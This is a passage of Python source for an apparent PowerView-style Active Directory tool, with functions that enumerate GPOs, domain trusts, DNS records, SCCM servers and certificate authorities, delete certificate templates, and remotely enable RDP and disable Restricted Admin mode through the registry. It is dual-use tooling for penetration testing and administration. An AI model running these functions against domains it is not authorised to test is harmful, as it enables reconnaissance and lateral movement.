						result = GPO.Helper._parse_preferences(file_path, conn, share)
						if result:
							config[section] = result
					elif section == 'Registry':
						fh = BytesIO()
						try:
							conn.getFile(share, file_path, fh.write)
							config[section] = GPO.Helper._parse_registry_pol(fh.getvalue())
						finally:
							fh.close()
					else:
						# Text-based files (Security, Scripts)
						fh = BytesIO()
						try:
							conn.getFile(share, file_path, fh.write)
							content = fh.getvalue()
							encoding = chardet.detect(content)["encoding"]
							if encoding:
								data = content.decode(encoding)
								if section == 'Security':
									config[section] = GPO.Helper._parse_inf_file(data)
								elif section == 'Scripts':
									config[section] = GPO.Helper._parse_scripts_ini(data)
						finally:
							fh.close()
				except Exception:
					logging.debug(f"[Get-GPOSettings] File not found or access denied: {file_path}")
			return config

		machine_paths = {
			'Security': '\\MACHINE\\Microsoft\\Windows NT\\SecEdit\\GptTmpl.inf',
			'Registry': '\\MACHINE\\Registry.pol',
			'Scripts': '\\MACHINE\\Scripts\\scripts.ini',
			'Preferences': '\\MACHINE\\Preferences'
		}
		user_paths = {
			'Registry': '\\USER\\Registry.pol',
			'Scripts': '\\USER\\Scripts\\scripts.ini',
			'Preferences': '\\USER\\Preferences'
		}

		policy_settings = []
		for entry in entries:
			try:
				gpcfilesyspath = entry['attributes']['gPCFileSysPath']
				base_path = ''.join(gpcfilesyspath.lower().split(share)[1:])

				policy_data = {
					'attributes': {
						'displayName': entry['attributes']['displayName'],
						'name': entry['attributes']['name'],
						'gPCFileSysPath': gpcfilesyspath,
						'machineConfig': _process_config_section(machine_paths, base_path),
						'userConfig': _process_config_section(user_paths, base_path)
					}
				}
				policy_settings.append(policy_data)

			except Exception as e:
				logging.error(f"[Get-GPOSettings] Error processing GPO: {str(e)}")
				continue
		return policy_settings

	def get_domaintrust(self, args=None, properties=None, identity=None, searchbase=None, search_scope=ldap3.SUBTREE, sd_flag=None, no_cache=False, no_vuln_check=False, raw=False):
		def_prop = [
			'objectClass',
			'name',
			'objectGUID',
			'securityIdentifier',
			'trustDirection',
			'trustPartner',
			'trustType',
			'trustAttributes',
			'flatName',
			'whenCreated',
			'whenChanged',
			"msDS-TrustForestTrustInfo"
		]

		if args and hasattr(args, 'properties') and args.properties:
			properties = set(args.properties)
		else:
			properties = set(properties or def_prop)
		if not searchbase:
			searchbase = args.searchbase if hasattr(args, 'searchbase') and args.searchbase else self.root_dn

		controls = security_descriptor_control(sdflags=sd_flag) if sd_flag else None

		no_cache = args.no_cache if hasattr(args, 'no_cache') and args.no_cache else no_cache
		no_vuln_check = args.no_vuln_check if hasattr(args, 'no_vuln_check') and args.no_vuln_check else no_vuln_check
		raw = args.raw if hasattr(args, 'raw') and args.raw else raw
		ldap_filter = ""
		identity_filter = ""
		identity_values = self._resolve_identity_values(identity, args)
		if identity_values:
			identity_filter = self._build_identity_filter(
				identity_values,
				lambda value: f"(name={value})"
			)
		
		if args and getattr(args, 'ldapfilter', None):
			logging.debug(f'[Get-DomainTrust] Using additional LDAP filter: {args.ldapfilter}')
			ldap_filter += f"{args.ldapfilter}"
		
		ldap_filter = f'(&(objectClass=trustedDomain){identity_filter}{ldap_filter})'
		logging.debug(f'[Get-DomainTrust] LDAP search filter: {ldap_filter}')

		return self.ldap_session.extend.standard.paged_search(
			searchbase, 
			ldap_filter, 
			attributes=list(properties), 
			paged_size=1000, 
			generator=True,
			controls=controls,
			search_scope=search_scope,
			no_cache=no_cache,
			no_vuln_check=no_vuln_check,
			raw=raw
		)

	def get_domaintrustmapping(self, args=None, no_cache=False, no_vuln_check=False, raw=False):
		"""
		Recursively enumerate trustedDomain objects starting from the current domain and
		hopping into every reachable trust partner. Mirrors PowerView.ps1's
		Get-DomainTrustMapping by flattening results into rows with SourceName / TargetName.

		Best-effort: partners we can't bind to (e.g. external forests with different creds)
		are logged and skipped, not fatal. A (source, target) visited-set prevents cycles
		between parent/child trusts.
		"""
		no_cache = args.no_cache if hasattr(args, 'no_cache') and args.no_cache else no_cache
		no_vuln_check = args.no_vuln_check if hasattr(args, 'no_vuln_check') and args.no_vuln_check else no_vuln_check
		raw = args.raw if hasattr(args, 'raw') and args.raw else raw
		no_recurse = bool(getattr(args, 'no_recurse', False))

		properties = [
			'name',
			'trustPartner',
			'trustDirection',
			'trustType',
			'trustAttributes',
			'flatName',
			'whenCreated',
			'whenChanged',
			'objectGUID',
			'securityIdentifier',
		]

		logging.debug(f"[Get-DomainTrustMapping] Starting trust enumeration from {self.domain} (recurse={not no_recurse})")

		queue = [self.domain]
		visited_domains = set()
		visited_pairs = set()
		results = []

		while queue:
			source_domain = queue.pop(0)
			source_key = source_domain.lower()
			if source_key in visited_domains:
				continue
			visited_domains.add(source_key)

			try:
				pv = self.get_domain_powerview(source_domain)
			except Exception as e:
				logging.warning(f"[Get-DomainTrustMapping] Skipping {source_domain}: cannot bind ({str(e)})")
				continue

			count = 0
			try:
				for entry in pv.get_domaintrust(
					properties=properties,
					no_cache=no_cache,
					no_vuln_check=no_vuln_check,
					raw=raw,
				):
					attrs = entry.get('attributes', {}) or {}
					target_name = attrs.get('trustPartner') or attrs.get('name')
					if not target_name:
						continue
					if isinstance(target_name, list):
						target_name = target_name[0] if target_name else None
						if not target_name:
							continue

					pair_key = (source_key, target_name.lower())
					if pair_key in visited_pairs:
						continue
					visited_pairs.add(pair_key)

					results.append({
						'attributes': {
							'SourceName': source_domain,
							'TargetName': target_name,
							'TrustType': attrs.get('trustType'),
							'TrustAttributes': attrs.get('trustAttributes'),
							'TrustDirection': attrs.get('trustDirection'),
							'WhenCreated': attrs.get('whenCreated'),
							'WhenChanged': attrs.get('whenChanged'),
						}
					})
					count += 1

					if not no_recurse and target_name.lower() not in visited_domains:
						queue.append(target_name)
			except Exception as e:
				logging.warning(f"[Get-DomainTrustMapping] Failed to enumerate trusts on {source_domain}: {str(e)}")
				continue

			logging.debug(f"[Get-DomainTrustMapping] Found {count} trust(s) on {source_domain}")

		if not results:
			logging.error("[Get-DomainTrustMapping] No trusts discovered")
		return results

	def convertfrom_uacvalue(self, value, args=None, output=False):
		values = UAC.parse_value_tolist(value)
		entries = []
		for v in values:
			entry = {
				"Name": v[0],
				"Value": v[1],
			}
			entries.append(
				{
					"attributes": dict(entry)
				}
			)
		return entries

	def convertto_sid(self, username):
		domain = None
		username = username.lower()
		if "\\" in username:
			domain, username = username.split("\\", 1)
			domain = domain.lower()

		try:
			same_domain = (
				domain is None
				or domain == self.domain.lower()
				or (self.flatName and domain == self.flatName.lower())
			)
			if not same_domain:
				entries = self.execute_in_domain(
					domain,
					self.get_domainobject,
					identity=username,
					properties=['objectSid']
				)
			else:
				entries = self.get_domainobject(
					identity=username,
					properties=['objectSid']
				)
			
			if len(entries) == 0:
				wk = resolve_WellKnownSID(username)
				if wk:
					return wk['objectSid']
				logging.warning(f"[ConvertTo-SID] User {username} not found in the domain or well-known SIDs")
				return
			elif len(entries) > 1:
				logging.warning(f"[ConvertTo-SID] Multiple objects found for {username}")
				return
			else:
				return entries[0]['attributes']['objectSid'][0] if isinstance(entries[0]['attributes']['objectSid'], list) else entries[0]['attributes']['objectSid']
		except Exception as e:
			wk = resolve_WellKnownSID(username)
			if wk:
				return wk['objectSid']
			logging.warning(f"[ConvertTo-SID] Error looking up SID for {username}: {str(e)}")
			return

	def convertfrom_sid(self, objectsid, searchbase=None, args=None, output=False, no_cache=False):
		no_cache = args.no_cache if hasattr(args, 'no_cache') and args.no_cache else no_cache
		identity = WELL_KNOWN_SIDS.get(objectsid)
		if not searchbase:
			searchbase = args.searchbase if hasattr(args, 'searchbase') and args.searchbase else self.root_dn
		no_cache = no_cache or getattr(getattr(self, 'args', None), 'no_cache', False)
		if not identity:
			ldap_filter = f"(objectSid={objectsid})"
			logging.debug(f"[ConvertFrom-SID] LDAP search filter: {ldap_filter}")

			entries = self.ldap_session.extend.standard.paged_search(
				searchbase, 
				ldap_filter, 
				attributes=['sAMAccountName', 'name', 'objectClass'], 
				paged_size=1000, 
				generator=True, 
				no_cache=no_cache,
				strip_entries=False
			)
			
			if len(entries) == 0:
				logging.debug(f"[ConvertFrom-SID] No objects found for {objectsid}")
				return objectsid
			elif len(entries) > 1:
				logging.warning(f"[ConvertFrom-SID] Multiple objects found for {objectsid}")
				return objectsid

			attrs = entries[0].get('attributes', {})
			obj_classes = attrs.get('objectClass') or []
			if isinstance(obj_classes, str):
				obj_classes = [obj_classes]
			is_fsp = any(str(c).casefold() == 'foreignsecurityprincipal' for c in obj_classes)

			sam_account_name = attrs.get('sAMAccountName')
			if isinstance(sam_account_name, list):
				sam_account_name = sam_account_name[0] if sam_account_name else None
			if sam_account_name:
				identity = sam_account_name if is_fsp else f"{self.flatName}\\{sam_account_name}"
			else:
				name = attrs.get('name')
				if isinstance(name, list):
					name = name[0] if name else None
				if not name:
					return objectsid
				identity = name if is_fsp else f"{self.flatName}\\{name}"

		if output:
			print("%s" % identity)
		return identity

	def get_domain(self, args=None, properties=None, identity=None, searchbase=None, search_scope=ldap3.SUBTREE, no_cache=False, no_vuln_check=False, raw=False, _fallback_retried=False):
		ADWSError = _lazy('ADWSError')
		properties = args.properties if hasattr(args, 'properties') and args.properties else properties
		if not properties:
			properties = ALL_ATTRIBUTES
		no_cache = args.no_cache if hasattr(args, 'no_cache') and args.no_cache else no_cache
		no_vuln_check = args.no_vuln_check if hasattr(args, 'no_vuln_check') and args.no_vuln_check else no_vuln_check
		raw = args.raw if hasattr(args, 'raw') and args.raw else raw
		searchbase = args.searchbase if hasattr(args, 'searchbase') and args.searchbase else searchbase
		if not searchbase:
			searchbase = self.root_dn
		search_scope = args.search_scope if hasattr(args, 'search_scope') and args.search_scope else search_scope
		ldap_filter = ""
		identity_filter = ""
		identity_values = self._resolve_identity_values(identity, args)
		if identity_values:
			def build_identity_filter(value):
				if is_dn(value):
					return f"(distinguishedName={value})"
				return f"(|(name={value})(distinguishedName={value}))"
			identity_filter = self._build_identity_filter(identity_values, build_identity_filter)

		if args and getattr(args, 'ldapfilter', None):
			logging.debug(f'[Get-Domain] Using additional LDAP filter: {args.ldapfilter}')
			ldap_filter += f'{args.ldapfilter}'

		ldap_filter = f'(&(objectClass=domain){identity_filter}{ldap_filter})'
		logging.debug(f'[Get-Domain] LDAP search filter: {ldap_filter}')

		try:
			return self.ldap_session.extend.standard.paged_search(
				searchbase,
				ldap_filter,
				attributes=properties,
				paged_size=1000,
				generator=True,
				search_scope=search_scope,
				no_cache=no_cache,
				no_vuln_check=no_vuln_check,
				raw=raw
			)
		except ADWSError as e:
			if not _fallback_retried and 'The size limit was exceeded' in str(e):
				logging.warning("[Get-Domain: ADWSError] The size limit was exceeded. Retrying with smaller attributes")
				fallback_properties = [
					'name',
					'objectGUID',
					'objectCategory',
					'dSCorePropagationData',
					'dc',
					'whenCreated',
					'whenChanged',
					'objectSid',
					'sAMAccountName',
					'userAccountControl',
					'memberOf',
					'objectClass',
					'distinguishedName',
					'ms-DS-MachineAccountQuota',
					'maxPwdAge',
					'minPwdAge',
					'instanceType'
				]
				return self.get_domain(args=None, properties=fallback_properties, identity=identity_values or identity, searchbase=searchbase, search_scope=search_scope, no_cache=no_cache, no_vuln_check=no_vuln_check, raw=raw, _fallback_retried=True)
			else:
				raise e

	def get_domaindnszone(self, identity=None, properties=None, legacy=False, forest=False, get_all=False, searchbase=None, args=None, search_scope=ldap3.LEVEL, no_cache=False, no_vuln_check=False, raw=False):
		def_prop = [
			'objectClass',
			'name',
			'distinguishedName',
			'whenCreated',
			'whenChanged',
			'objectGUID',
			'objectCategory',
			'dSCorePropagationData',
			'dc'
		]

		args = args or self.args
		properties = properties or def_prop
		legacy = args.legacy if hasattr(args, 'legacy') and args.legacy else legacy
		forest = args.forest if hasattr(args, 'forest') and args.forest else forest
		no_cache = args.no_cache if hasattr(args, 'no_cache') and args.no_cache else no_cache
		no_vuln_check = args.no_vuln_check if hasattr(args, 'no_vuln_check') and args.no_vuln_check else no_vuln_check
		raw = args.raw if hasattr(args, 'raw') and args.raw else raw
		searchbase = args.searchbase if hasattr(args, 'searchbase') and args.searchbase else searchbase
		identity_values = self._resolve_identity_values(identity, args)

		if not searchbase:
			naming_contexts = getattr(self, 'naming_contexts', [])
			if naming_contexts:
				domain_dnszones_dn = next((ctx for ctx in naming_contexts if ctx.casefold().startswith("dc=domaindnszones")), None)
				forest_dnszones_dn = next((ctx for ctx in naming_contexts if ctx.casefold().startswith("dc=forestdnszones")), None)
			else:
				domain_dnszones_dn = None
				forest_dnszones_dn = None
			domain_dnszone_base = f"CN=MicrosoftDNS,{domain_dnszones_dn}" if domain_dnszones_dn else f"CN=MicrosoftDNS,DC=DomainDnsZones,{self.root_dn}"
			forest_dnszone_base = f"CN=MicrosoftDNS,{forest_dnszones_dn}" if forest_dnszones_dn else f"CN=MicrosoftDNS,DC=ForestDnsZones,{self.root_dn}"
			system_dnszone_base = f"CN=MicrosoftDNS,CN=System,{self.root_dn}"
			if get_all:
				searchbase = [forest_dnszone_base, domain_dnszone_base, system_dnszone_base]
			else:
				if forest:
					searchbase = forest_dnszone_base
				else:
					if legacy:
						searchbase = system_dnszone_base
					else:
						searchbase = [forest_dnszone_base, domain_dnszone_base]

		identity_filter = ""
		if identity_values:
			identity_filter = self._build_identity_filter(
				identity_values,
				lambda value: f"(distinguishedName={value})" if is_dn(value) else f"(name={value})"
			)
		
		ldap_filter = f"(&(objectClass=dnsZone){identity_filter})"

		bases = searchbase if isinstance(searchbase, list) else [searchbase]
		entries = []
		for base in bases:
			logging.debug(f"[Get-DomainDNSZone] Search base: {base}")
			logging.debug(f"[Get-DomainDNSZone] LDAP Filter string: {ldap_filter}")
			try:
				entries.extend(self.ldap_session.extend.standard.paged_search(
					base,
					ldap_filter,
					attributes=properties,
					paged_size=1000,
					generator=False,
					search_scope=search_scope,
					no_cache=no_cache,
					no_vuln_check=no_vuln_check,
					raw=raw
				))
			except ldap3.core.exceptions.LDAPNoSuchObjectResult:
				logging.error(f"[Get-DomainDNSZone] No such object: {base}. Skipping...")
				continue

		if not legacy and not forest:
			for entry in entries:
				if entry.get('attributes', {}).get('name') and entry.get('dn'):
					if entry.get('attributes', {}).get('type'):
						continue

					dn_lower = entry['dn'].lower()
					if 'domaindnszone' in dn_lower:
						entry['attributes']['type'] = 'domain'
					elif 'forestdnszone' in dn_lower:
						entry['attributes']['type'] = 'forest'
					elif 'cn=system,' in dn_lower:
						entry['attributes']['type'] = 'legacy'

		return entries

	def get_domaindnsrecord(self, identity=None, zonename=None, properties=None, legacy=False, forest=False, record_type=None, searchbase=None, args=None, search_scope=ldap3.SUBTREE, no_cache=False, no_vuln_check=False, raw=False):
		def_prop = [
			'name',
			'distinguishedName',
			'dnsRecord',
			'whenCreated',
			'uSNChanged',
			'objectCategory',
			'objectGUID',
			'objectClass'
		]

		zonename = args.zonename if hasattr(args, 'zonename') and args.zonename else zonename
		legacy = args.legacy if hasattr(args, 'legacy') and args.legacy else legacy
		forest = args.forest if hasattr(args, 'forest') and args.forest else forest
		record_type = args.record_type if hasattr(args, 'record_type') and args.record_type else record_type
		args = args or self.args
		no_cache = args.no_cache if hasattr(args, 'no_cache') and args.no_cache else no_cache
		no_vuln_check = args.no_vuln_check if hasattr(args, 'no_vuln_check') and args.no_vuln_check else no_vuln_check
		raw = args.raw if hasattr(args, 'raw') and args.raw else raw
		searchbase = args.searchbase if hasattr(args, 'searchbase') and args.searchbase else searchbase
		identity_values = self._resolve_identity_values(identity, args)
		identity_filter = self._build_identity_filter(
			identity_values,
			lambda value: f"(distinguishedName={value})" if is_dn(value) else f"(name={value})"
		)

		if not searchbase:
			naming_contexts = getattr(self, 'naming_contexts', [])
			if naming_contexts:
				domain_dnszones_dn = next((ctx for ctx in naming_contexts if ctx.casefold().startswith("dc=domaindnszones")), None)
				forest_dnszones_dn = next((ctx for ctx in naming_contexts if ctx.casefold().startswith("dc=forestdnszones")), None)
			else:
				domain_dnszones_dn = None
				forest_dnszones_dn = None
			domain_dnszone_base = f"CN=MicrosoftDNS,{domain_dnszones_dn}" if domain_dnszones_dn else f"CN=MicrosoftDNS,DC=DomainDnsZones,{self.root_dn}"
			forest_dnszone_base = f"CN=MicrosoftDNS,{forest_dnszones_dn}" if forest_dnszones_dn else f"CN=MicrosoftDNS,DC=ForestDnsZones,{self.root_dn}"
			system_dnszone_base = f"CN=MicrosoftDNS,CN=System,{self.root_dn}"
			if forest:
				searchbase = forest_dnszone_base
			else:
				if legacy:
					searchbase = system_dnszone_base
				else:
					searchbase = [forest_dnszone_base, domain_dnszone_base]

		zones = self.get_domaindnszone(identity=zonename, properties=['distinguishedName'], searchbase=searchbase, no_cache=no_cache)
		if not zones:
			logging.error(f"[Get-DomainDNSRecord] No zones found")
			return []

		query_props = list(properties) if properties else list(def_prop)
		if record_type and not any(p.casefold() == 'dnsrecord' for p in query_props):
			query_props.append('dnsRecord')

		processed_entries = []
		
		for zone in zones:
			zoneDN = zone['attributes']['distinguishedName']
			
			ldap_filter = f"(&(objectClass=dnsNode){identity_filter})"
				
			logging.debug(f"[Get-DomainDNSRecord] Search base: {zoneDN}")
			logging.debug(f"[Get-DomainDNSRecord] LDAP Filter string: {ldap_filter}")
			
			try:
				# Use the enhanced paged_search which already handles entry filtering and stripping
				dns_entries = self.ldap_session.extend.standard.paged_search(
					zoneDN, 
					ldap_filter,
					attributes=query_props, 
					paged_size=1000, 
					generator=False,
					search_scope=search_scope, 
					no_cache=no_cache, 
					no_vuln_check=no_vuln_check,
					raw=raw
				)
			except ldap3.core.exceptions.LDAPNoSuchObjectResult:
				logging.error(f"[Get-DomainDNSRecord] No such object: {zoneDN}. Skipping...")
				continue
			
			# Process the DNS records
			for entry in dns_entries:
				if 'dnsRecord' in entry['attributes']:
					dns_records = entry['attributes']['dnsRecord']
					if not isinstance(dns_records, list):
						dns_records = [dns_records]
					
					for record in dns_records:
						if not isinstance(record, bytes):
							record = record.encode()
						
						dr = DNS_RECORD(record)
						parsed_data = DNS_UTIL.parse_record_data(dr)
						if record_type:
							parsed_type = parsed_data.get('RecordType') if isinstance(parsed_data, dict) else None
							if not parsed_type or parsed_type.lower() != record_type.lower():
								continue

						new_attrs = {
							'TTL': dr['TtlSeconds'],
							'TimeStamp': dr['TimeStamp'],
							'UpdatedAtSerial': dr['Serial'],
						}
						if isinstance(parsed_data, dict):
							new_attrs.update(parsed_data)
						processed_entry = modify_entry(entry.copy(), new_attributes=new_attrs)
						
						if properties:
							new_dict = filter_entry(processed_entry["attributes"], properties)
						else:
							new_dict = processed_entry["attributes"]
						
						processed_entries.append({
							"attributes": new_dict
						})
				elif not record_type:
					processed_entries.append(entry)
			
		return processed_entries

	def get_domainsccm(self, args=None, properties=None, identity=None, searchbase=None, search_scope=ldap3.SUBTREE, no_cache=False, no_vuln_check=False, raw=False):
		SCCM = _lazy('SCCM')
		catalog = SchemaCatalog.from_server(getattr(self, 'ldap_server', None))
		if catalog.available and not catalog.has_class('mSSMSManagementPoint'):
			logging.info('[Get-DomainSCCM] The directory schema does not contain SCCM management points')
			return []
		def_prop = [
			"cn",
			"distinguishedname",
			"instanceType",
			"name",
			"objectGUID",
			"dNSHostName",
			"mSSMSSiteCode",
			"mSSMSDefaultMP",
			"mSSMSMPName",
			"mSSMSDeviceManagementPoint",
			"mSSMSVersion",
			"mSSMSCapabilities",
		]
		properties = def_prop if not properties else properties
		no_cache = args.no_cache if hasattr(args, 'no_cache') and args.no_cache else no_cache
		no_vuln_check = args.no_vuln_check if hasattr(args, 'no_vuln_check') and args.no_vuln_check else no_vuln_check
		raw = args.raw if hasattr(args, 'raw') and args.raw else raw
		identity_values = self._resolve_identity_values(identity, args)
		if not identity_values:
			identity_values = ['*']
		identity_filter = self._build_identity_filter(
			identity_values,
			lambda value: f"(|(name={value})(distinguishedName={value}))"
		)

		if not searchbase:
			searchbase = args.searchbase if hasattr(args, 'searchbase') and args.searchbase else self.root_dn 

		ldap_filter = ""
		if args:
			if args.ldapfilter:
				logging.debug(f'[Get-DomainSCCM] Using additional LDAP filter: {args.ldapfilter}')
				ldap_filter += f'{args.ldapfilter}'

		ldap_filter = f'(&(objectClass=mSSMSManagementPoint){identity_filter}{ldap_filter})'

		logging.debug(f'[Get-DomainSCCM] LDAP search filter: {ldap_filter}')

		entries = self.ldap_session.extend.standard.paged_search(
			searchbase, 
			ldap_filter, 
			attributes=properties, 
			paged_size=1000, 
			generator=True, 
			search_scope=search_scope, 
			no_cache=no_cache, 
			no_vuln_check=no_vuln_check,
			raw=raw
		)

		if getattr(args, 'check_datalib', False):
			if not entries:
				logging.info("[Get-DomainSCCM] No server found in domain. Skipping...")
				return entries

			for entry in entries:
				attributes = entry.get('attributes', {})
				target = next((value for key, value in attributes.items() if key.casefold() == 'dnshostname'), None)
				if isinstance(target, list):
					target = target[0] if target else None
				if not target:
					continue
				probe = SCCM(target)
				probe.check_datalib_endpoint()
				if not probe.http_enabled():
					address = host2ip(target, self.nameserver, 3, use_system_ns=self.use_system_nameserver)
					if address and address != target:
						probe = SCCM(address)
						probe.check_datalib_endpoint()
				attributes.update({
					'DatalibEndpoint': probe.http_enabled(),
					'DatalibEndpointAllowAnonymous': probe.http_anonymous_enabled(),
				})

		return entries

	def get_domainsccmdatalib(self):
		raise NotImplementedError('SCCM Datalib content enumeration is not implemented. Use Get-DomainSCCM -CheckDatalib to check endpoint availability.')

	def get_domainca(self, args=None, identity=None, properties=None, check_all=False, search_scope=ldap3.SUBTREE, no_cache=False, no_vuln_check=False, raw=False):
		CAEnum = _lazy('CAEnum')
		def_prop = [
			"cn",
			"name",
			"dNSHostName",
			"cACertificateDN",
			"cACertificate",
			"certificateTemplates",
			"objectGUID",
			"distinguishedName",
			"displayName"
		]
		properties = args.properties if hasattr(args, 'properties') and args.properties else (properties if properties else def_prop)
		no_cache = args.no_cache if hasattr(args, 'no_cache') and args.no_cache else no_cache
		no_vuln_check = args.no_vuln_check if hasattr(args, 'no_vuln_check') and args.no_vuln_check else no_vuln_check
		raw = args.raw if hasattr(args, 'raw') and args.raw else raw
		check_all = args.check_all if hasattr(args, 'check_all') else check_all
		identity = identity if identity is not None else (args.identity if hasattr(args, 'identity') and args.identity else None)

		ca_fetch = CAEnum(self, check_all=check_all)
		entries = ca_fetch.fetch_enrollment_services(
			identity=identity,
			properties=properties, 
			search_scope=search_scope, 
			no_cache=no_cache, 
			no_vuln_check=no_vuln_check,
			raw=raw,
			include_sd=True if check_all else False
		)
	
		if check_all:
			# check for web enrollment
			for i in range(len(entries)):
				# check if entries[i]['attributes']['dNSHostName'] is a list
				if isinstance(entries[i]['attributes']['dNSHostName'], list):
					target_name = entries[i]['attributes']['dNSHostName'][0]
				else:
					target_name = entries[i]['attributes']['dNSHostName']

				if not target_name:
					logging.warning(f"[Get-DomainCA] No DNS hostname found for {entries[i].get('dn')}")
					continue

				# resolve target name to IP
				target_ip = host2ip(target_name, self.nameserver, 3, use_system_ns=self.use_system_nameserver)

				web_enrollment = ca_fetch.check_web_enrollment(target_name)

				if not any(web_enrollment) and target_ip and (target_ip.casefold() != target_name.casefold()):
					logging.debug("[Get-DomainCA] Trying to check web enrollment with IP")
					web_enrollment = ca_fetch.check_web_enrollment(target_ip)


				# Final modification
				entries[i] = modify_entry(
					entries[i],
					new_attributes = {
						"WebEnrollment": web_enrollment
					},
					remove = ["nTSecurityDescriptor"]
				)
		return entries

	def remove_domaincatemplate(self, identity, searchbase=None, args=None):
		CAEnum = _lazy('CAEnum')
		if not searchbase:
			searchbase = args.searchbase if hasattr(args, 'searchbase') and args.searchbase else f"CN=Certificate Templates,CN=Public Key Services,CN=Services,{self.configuration_dn}"
		identity_values = self._resolve_identity_values(identity, args)
		if len(identity_values) > 1:
			results = []
			for ident in identity_values:
				results.append(self.remove_domaincatemplate(ident, searchbase=searchbase, args=args))
			return all(result is True for result in results)
		identity = identity_values[0] if identity_values else None
		ca_fetch = CAEnum(self)
		templates = ca_fetch.get_certificate_templates(
			properties=['name', 'distinguishedName', 'msPKI-Cert-Template-OID'],
			ca_search_base=searchbase,
			identity=identity,
		)
		if len(templates) > 1:
			logging.error(f"[Remove-DomainCATemplate] Multiple certificates found with name {identity}")
			return False
		if len(templates) == 0:
			logging.error(f"[Remove-DomainCATemplate] Template {identity} not found in domain")
			return False

		tmpl_attrs = templates[0].get('attributes', {})
		tmpl_name = tmpl_attrs.get('name')
		tmpl_dn = tmpl_attrs.get('distinguishedName') or templates[0].get('dn')
		oid = tmpl_attrs.get('msPKI-Cert-Template-OID')

		# unissue the template from any CAs
		cas = ca_fetch.fetch_enrollment_services()
		for ca in cas:
			ca_dn = ca.get('attributes', {}).get('distinguishedName') or ca.get('dn')
			if not ca_dn or not tmpl_name:
				continue
			if self.ldap_session.modify(ca_dn, {'certificateTemplates': [(ldap3.MODIFY_DELETE, [tmpl_name])]}):
				logging.debug(f"[Remove-DomainCATemplate] Template {tmpl_name} is no longer issued")
			else:
				logging.warning(f"[Remove-DomainCATemplate] Failed to remove template from CA. Skipping...")
		
		# delete template oid
		if oid:
			template_oid = self.get_domainobject(identity_filter=f'(msPKI-Cert-Template-OID={escape_filter_chars(oid)})', searchbase=f"CN=OID,CN=Public Key Services,CN=Services,{self.configuration_dn}", properties=['distinguishedName'])
			if len(template_oid) > 1:
				logging.error("[Remove-DomainCATemplate] Multiple OIDs found. Ignoring..")
			elif len(template_oid) == 0:
				logging.error("[Remove-DomainCATemplate] Template OID not found in domain. Ignoring...")
			else:
				oid_dn = template_oid[0]['attributes']['distinguishedName']
				logging.debug(f"[Remove-DomainCATemplate] Found template oid {oid_dn}")
				logging.debug(f"[Remove-DomainCATemplate] Deleting {oid_dn}")
				if self.ldap_session.delete(oid_dn):
					logging.debug(f"[Remove-DomainCATemplate] Template oid {oid} removed")
				else:
					logging.warning(f"[Remove-DomainCATemplate] Failed to remove template oid {oid}. Ignoring...")

		# delete template
		if tmpl_dn and self.ldap_session.delete(tmpl_dn):
			logging.info(f"[Remove-DomainCATemplate] Success! {identity} template deleted")
			return True
		else:
			logging.error(self.ldap_session.result['message'] if self.args.debug else f"[Remove-DomainCATemplate] Failed to delete template {identity} from certificate store")
			return False

	def unlock_adaccount(self, identity=None, searchbase=None, no_cache=False, args=None):
		no_cache = args.no_cache if hasattr(args, 'no_cache') and args.no_cache else no_cache
		if not searchbase:
			searchbase = args.searchbase if hasattr(args, 'searchbase') and args.searchbase else self.root_dn
		identity_values = self._resolve_identity_values(identity, args)
		if len(identity_values) > 1:
			results = []
			for ident in identity_values:
				results.append(self.unlock_adaccount(identity=ident, searchbase=searchbase, no_cache=no_cache, args=args))
			return all(result is True for result in results)
		identity = identity_values[0] if identity_values else None
		
		# check if identity exists
		identity_object = self.get_domainobject(identity=identity, searchbase=searchbase, properties=["distinguishedName","sAMAccountName","lockoutTime"], no_cache=no_cache, raw=True)
		if len(identity_object) > 1:
			logging.error(f"[Unlock-ADAccount] More then one identity found. Use distinguishedName instead.")
			return False
		elif len(identity_object) == 0:
			logging.error(f"[Unlock-ADAccount] Identity {identity} not found in domain")
			return False

		# check if its really locked
		identity_dn = identity_object[0].get("attributes",{}).get("distinguishedName")
		identity_san = identity_object[0].get("attributes",{}).get("sAMAccountName")
		identity_lockouttime = identity_object[0].get("raw_attributes",{}).get("lockoutTime")

		logging.debug(f"[Unlock-ADAccount] Identity {identity_san} found in domain")

		if not identity_lockouttime:
			logging.warning(f"[Unlock-ADAccount] lockoutTime attribute not found. Probably not locked.")
			return False
		
		if isinstance(identity_lockouttime, list):
			identity_lockouttime = identity_lockouttime[0]
		locked = int(identity_lockouttime)

		if not locked or locked == 0:
			logging.warning(f"[Unlock-ADAccount] Account {identity_san} is not in locked state.")
			return False

		logging.debug("[Unlock-ADAccount] Modifying lockoutTime attribute")
		succeed = self.set_domainobject(  
								identity_dn,
								_set = {
										'attribute': 'lockoutTime',
										'value': '0'
									},
							  )

		if succeed:
			logging.info(f"[Unlock-ADAccount] Account {identity_san} unlocked")
			return True
		else:
			logging.info(f"[Unlock-ADAccount] Failed to unlock {identity_san}")
			return False

	def enable_rdp(self, computer=None, no_verify=False, disable_restricted_admin=False, args=None):
		RemoteOperations = _lazy('RemoteOperations')
		computer = args.computer if hasattr(args, 'computer') and args.computer else computer
		no_verify = args.no_verify if hasattr(args, 'no_verify') and args.no_verify else no_verify
		disable_restricted_admin = args.disable_restricted_admin if hasattr(args, 'disable_restricted_admin') and args.disable_restricted_admin else disable_restricted_admin

		identity = self._resolve_host(computer)
		if not identity:
			logging.error(f"[Enable-RDP] Failed to resolve hostname {computer}")
			return False
		
		port_open = False
		if not no_verify:
			if check_tcp_port(identity, 3389, timeout=10, retries=1, retry_delay=0.3):
				logging.error(f"[Enable-RDP] {computer} RDP port 3389 is already open")
				port_open = True
		
		succeed = True
		if not port_open:
			dce = None
			try:
				reg = RemoteOperations(self.conn)
				dce = reg.connect(identity)
				succeed = bool(reg.add(dce, 'HKLM\\System\\CurrentControlSet\\Control\\Terminal Server', 'fDenyTSConnections', 'REG_DWORD', "0"))
				if succeed:
					logging.info(f"[Enable-RDP] RDP enabled on {computer}")
				else:
					logging.error(f"[Enable-RDP] Failed to enable RDP on {computer}")
			except Exception as e:
				succeed = False
				if self.args.stack_trace:
					raise e
				else:
					logging.error(f"[Enable-RDP] Failed to enable RDP on {computer}: {e}")
			finally:
				if dce is not None:
					try:
						dce.disconnect()
					except Exception:
						pass

		if disable_restricted_admin:
			dce = None
			try:
				reg = RemoteOperations(self.conn)
				dce = reg.connect(identity)
				ra_ok = bool(reg.add(dce, 'HKLM\\System\\CurrentControlSet\\Control\\Lsa', 'DisableRestrictedAdmin', 'REG_DWORD', "0"))
				if ra_ok:
					logging.info(f"[Enable-RDP] Disabled restricted admin on {computer}")
				else:
